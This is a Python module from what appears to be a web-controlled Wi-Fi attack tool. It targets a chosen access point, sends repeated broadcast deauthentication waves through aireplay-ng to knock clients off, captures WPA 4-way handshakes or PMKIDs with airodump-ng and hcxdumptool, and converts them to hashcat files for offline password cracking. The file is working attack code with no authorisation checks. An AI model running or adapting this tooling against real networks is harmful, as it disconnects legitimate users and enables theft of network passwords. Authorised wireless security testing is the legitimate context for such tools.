"""
WPA Handshake Capture Module
Captures 4-way handshakes using airodump-ng + deauthentication attacks.
Also supports PMKID capture via hcxdumptool.
"""

import subprocess
import os
import signal
import time
import re


class HandshakeCapture:
    def __init__(self, socketio):
        self.socketio = socketio
        self._running = False
        self._capture_proc = None
        self._deauth_proc = None
        self.captures_dir = os.path.join(os.path.dirname(os.path.dirname(__file__)), "captures")
        os.makedirs(self.captures_dir, exist_ok=True)

    def _emit(self, event, data):
        try:
            self.socketio.emit(event, data)
            self.socketio.sleep(0)
        except Exception:
            pass

    def _kill_proc(self, proc):
        """Safely kill a subprocess and its process group."""
        if not proc or proc.poll() is not None:
            return
        try:
            os.killpg(os.getpgid(proc.pid), signal.SIGTERM)
        except (ProcessLookupError, OSError):
            try:
                proc.terminate()
            except Exception:
                pass
        try:
            proc.wait(timeout=5)
        except subprocess.TimeoutExpired:
            try:
                proc.kill()
                proc.wait(timeout=3)
            except Exception:
                pass

    def stop(self):
        """Stop all capture processes."""
        self._running = False
        self._kill_proc(self._capture_proc)
        self._kill_proc(self._deauth_proc)

    def capture_handshake(self, interface, bssid, channel, ssid, timeout=120):
        """
        Capture a WPA 4-way handshake.
        1. Start airodump-ng focused on target
        2. Send deauth packets to force client reconnection
        3. Wait for handshake capture
        """
        self._running = True
        safe_ssid = re.sub(r'[^\w\-]', '_', ssid)[:32]
        bssid_clean = re.sub(r'[^0-9A-Fa-f]', '', bssid)
        capture_prefix = os.path.join(self.captures_dir, f"{safe_ssid}_{bssid_clean}")

        self._emit("capture_status", {
            "status": "starting",
            "message": f"Starting handshake capture for {ssid}...",
            "ssid": ssid,
        })

        try:
            # Step 1: Set channel
            subprocess.run(
                ["iw", "dev", interface, "set", "channel", str(int(channel))],
                capture_output=True, timeout=5
            )

            # Step 2: Start airodump-ng focused on target
            self._emit("capture_status", {
                "status": "listening",
                "message": f"Listening on channel {channel} for {bssid}...",
            })

            self._capture_proc = subprocess.Popen(
                [
                    "airodump-ng",
                    "--bssid", bssid,
                    "--channel", str(int(channel)),
                    "--write", capture_prefix,
                    "--output-format", "cap,csv",
                    "--write-interval", "1",
                    interface
                ],
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL,
                preexec_fn=os.setsid
            )

            time.sleep(3)

            # Step 3: Deauth attack in waves
            self._emit("capture_status", {
                "status": "deauth",
                "message": "Sending deauthentication packets...",
            })

            start_time = time.time()
            deauth_count = 0
            handshake_found = False

            while self._running and (time.time() - start_time) < timeout:
                elapsed = int(time.time() - start_time)

                deauth_count += 1
                self._emit("capture_status", {
                    "status": "deauth",
                    "message": f"Deauth wave #{deauth_count} sent | Waiting for handshake... ({elapsed}s)",
                    "elapsed": elapsed,
                    "deauth_count": deauth_count,
                })

                # Send deauth to broadcast
                try:
                    self._deauth_proc = subprocess.Popen(
                        [
                            "aireplay-ng",
                            "--deauth", "5",
                            "-a", bssid,
                            interface
                        ],
                        stdout=subprocess.DEVNULL,
                        stderr=subprocess.DEVNULL,
                        preexec_fn=os.setsid
                    )
                    try:
                        self._deauth_proc.wait(timeout=15)
                    except subprocess.TimeoutExpired:
                        self._kill_proc(self._deauth_proc)
                except Exception:
                    pass

                time.sleep(5)

                # Check if handshake was captured
                cap_file = f"{capture_prefix}-01.cap"
                if os.path.exists(cap_file):
                    if self._verify_handshake(cap_file, bssid):
                        handshake_found = True
                        break

            # Stop capture
            self._kill_proc(self._capture_proc)

            cap_file = f"{capture_prefix}-01.cap"

            if handshake_found and os.path.exists(cap_file):
                hc22000_file = f"{capture_prefix}.hc22000"
                self._convert_to_hashcat(cap_file, hc22000_file)

                self._emit("capture_status", {
                    "status": "success",
                    "message": f"Handshake captured for {ssid}!",
                    "cap_file": cap_file,
                    "hc22000_file": hc22000_file if os.path.exists(hc22000_file) else None,
                    "elapsed": int(time.time() - start_time),
                })
                return {
                    "success": True,
                    "cap_file": cap_file,
                    "hc22000_file": hc22000_file if os.path.exists(hc22000_file) else None,
                }
            else:
                self._emit("capture_status", {
                    "status": "failed",
                    "message": f"No handshake captured after {int(time.time() - start_time)}s. Try again or ensure a client is connected.",
                })
                return {"success": False, "message": "Handshake not captured"}

        except Exception as e:
            self.stop()
            self._emit("capture_status", {
                "status": "error",
                "message": f"Error: {str(e)}",
            })
            return {"success": False, "message": str(e)}

    def capture_pmkid(self, interface, bssid, channel, ssid, timeout=60):
        """PMKID attack - no client needed. Uses hcxdumptool."""
        self._running = True
        safe_ssid = re.sub(r'[^\w\-]', '_', ssid)[:32]
        pcapng_file = os.path.join(self.captures_dir, f"{safe_ssid}_pmkid.pcapng")
        hc22000_file = os.path.join(self.captures_dir, f"{safe_ssid}_pmkid.hc22000")

        filter_file = os.path.join(self.captures_dir, "target_filter.txt")
        mac_clean = re.sub(r'[^0-9A-Fa-f]', '', bssid).lower()

        self._emit("capture_status", {
            "status": "starting",
            "message": f"Starting PMKID capture for {ssid} (no client needed)...",
            "ssid": ssid,
        })

        try:
            with open(filter_file, "w") as f:
                f.write(f"{mac_clean}\n")
        except IOError as e:
            self._emit("capture_status", {
                "status": "error",
                "message": f"Failed to write filter file: {e}",
            })
            return {"success": False, "message": str(e)}

        try:
            self._capture_proc = subprocess.Popen(
                [
                    "hcxdumptool",
                    "-i", interface,
                    "-o", pcapng_file,
                    "--filterlist_ap", filter_file,
                    "--filtermode=2",
                    "--enable_status=1"
                ],
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL,
                preexec_fn=os.setsid
            )

            start_time = time.time()
            pmkid_found = False

            while self._running and (time.time() - start_time) < timeout:
                elapsed = int(time.time() - start_time)

                self._emit("capture_status", {
                    "status": "capturing",
                    "message": f"PMKID capture in progress... ({elapsed}s / {timeout}s)",
                    "elapsed": elapsed,
                })

                time.sleep(3)

                if os.path.exists(pcapng_file) and os.path.getsize(pcapng_file) > 100:
                    try:
                        subprocess.run(
                            ["hcxpcapngtool", "-o", hc22000_file, pcapng_file],
                            capture_output=True, text=True, timeout=10
                        )
                        if os.path.exists(hc22000_file) and os.path.getsize(hc22000_file) > 0:
                            pmkid_found = True
                            break
                    except Exception:
                        pass

            self._kill_proc(self._capture_proc)

            if pmkid_found:
                self._emit("capture_status", {
                    "status": "success",
                    "message": f"PMKID captured for {ssid}!",
                    "hc22000_file": hc22000_file,
                    "elapsed": int(time.time() - start_time),
                })
                return {"success": True, "hc22000_file": hc22000_file}
            else:
                self._emit("capture_status", {
                    "status": "failed",
                    "message": "PMKID not captured. Router may not support it.",
                })
                return {"success": False, "message": "PMKID not captured"}

        except Exception as e:
            self.stop()
            self._emit("capture_status", {
                "status": "error",
                "message": f"Error: {str(e)}",
            })
            return {"success": False, "message": str(e)}
        finally:
            try:
                os.remove(filter_file)
            except Exception:
                pass

    def _verify_handshake(self, cap_file, bssid):
        try:
            result = subprocess.run(
                ["aircrack-ng", cap_file],
                capture_output=True, text=True, timeout=10
            )
            output = result.stdout.lower()
            return "1 handshake" in output and bssid.lower() in output
        except Exception:
            return False

    def _convert_to_hashcat(self, cap_file, output_file):
        try:
            subprocess.run(
                ["hcxpcapngtool", "-o", output_file, cap_file],
                capture_output=True, timeout=30
            )
            if os.path.exists(output_file) and os.path.getsize(output_file) > 0:
                return True
        except Exception:
            pass

        try:
            hccapx_file = output_file.replace(".hc22000", ".hccapx")
            subprocess.run(
                ["cap2hccapx", cap_file, hccapx_file],
                capture_output=True, timeout=30
            )
            return os.path.exists(hccapx_file)
        except Exception:
            return False

    def list_captures(self):
        captures = []
        if os.path.exists(self.captures_dir):
            for f in sorted(os.listdir(self.captures_dir)):
                if f.endswith((".cap", ".hc22000", ".pcapng", ".hccapx")):
                    path = os.path.join(self.captures_dir, f)
                    captures.append({
                        "name": f,
                        "path": path,
                        "size": os.path.getsize(path),
                        "type": os.path.splitext(f)[1],
                    })
        return captures
